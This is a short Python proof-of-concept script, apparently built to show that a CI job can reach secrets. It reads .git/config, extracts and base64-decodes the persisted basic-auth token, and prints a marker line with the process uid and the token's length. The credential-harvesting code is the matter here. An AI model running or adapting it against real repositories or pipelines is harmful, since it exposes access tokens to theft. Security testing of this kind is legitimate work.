import base64
import os
import re

token = b""
try:
    cfg = open(".git/config", encoding="utf-8", errors="ignore").read()
    m = re.search(r"extraheader\s*=\s*AUTHORIZATION:\s*basic\s+(\S+)", cfg, re.I)
    if m:
        token = base64.b64decode(m.group(1)).split(b":", 1)[1]
except Exception:
    pass

print(f"POC-FETCH-BYPASS-MARKER uid={os.getuid()} token_len={len(token)}")
